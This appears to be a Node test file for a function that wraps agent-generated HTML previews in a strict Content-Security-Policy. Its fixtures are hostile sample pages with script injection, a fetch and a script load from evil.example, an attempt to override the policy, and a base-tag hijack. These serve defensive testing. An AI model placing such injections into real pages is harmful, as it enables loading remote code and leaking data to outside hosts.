import { test } from "node:test";
import assert from "node:assert/strict";

// The frame's page takes its colours from the Talaria page: the least of a page it needs here.
Object.assign(document, { querySelector: () => null, documentElement: {} });
Object.assign(globalThis, { getComputedStyle: () => ({ getPropertyValue: (name: string) => `var-of${name}` }) });

const { frameDocument } = await import("../src/agentFiles");

const POLICY = /<meta http-equiv="Content-Security-Policy" content="([^"]*)">/;

test("the policy comes before anything of the page's", () => {
  const pages = [
    "<script>fetch('https://evil.example')</script><p>hi</p>",
    "<!doctype html><html><head><script src=https://evil.example/x.js></script></head><body>x</body></html>",
    "  <!DOCTYPE html>\n<meta http-equiv=\"Content-Security-Policy\" content=\"default-src *\"><img src=https://evil.example/p>",
    "<!-- <!doctype html> --><base href=https://evil.example/><script>1</script>",
  ];
  for (const page of pages) {
    const html = frameDocument(page, false);
    assert.ok(html.startsWith('<!doctype html><meta http-equiv="Content-Security-Policy"'), page);
    const rest = page.replace(/^\s*<!doctype[^>]*>/i, "");
    assert.equal(html.match(POLICY)!.index, "<!doctype html>".length);
    // The whole of the page follows the policy and the theme, unchanged.
    assert.ok(html.endsWith(rest), page);
    assert.ok(html.lastIndexOf(rest) > html.indexOf("</style>"), page);
  }
});

test("the policy allows nothing from the network", () => {
  const policy = frameDocument("<p>x</p>", false).match(POLICY)![1];
  assert.match(policy, /default-src 'none'/);
  assert.match(policy, /form-action 'none'/);
  assert.doesNotMatch(policy, /https?:|\*|'self'/);
});

test("only a card that fits its height gets the measuring script, after the page", () => {
  const page = "<p>x</p>";
  assert.ok(!frameDocument(page, false).includes("talariaPreviewHeight"));
  const measured = frameDocument(page, true);
  assert.ok(measured.indexOf("talariaPreviewHeight") > measured.indexOf(page));
});
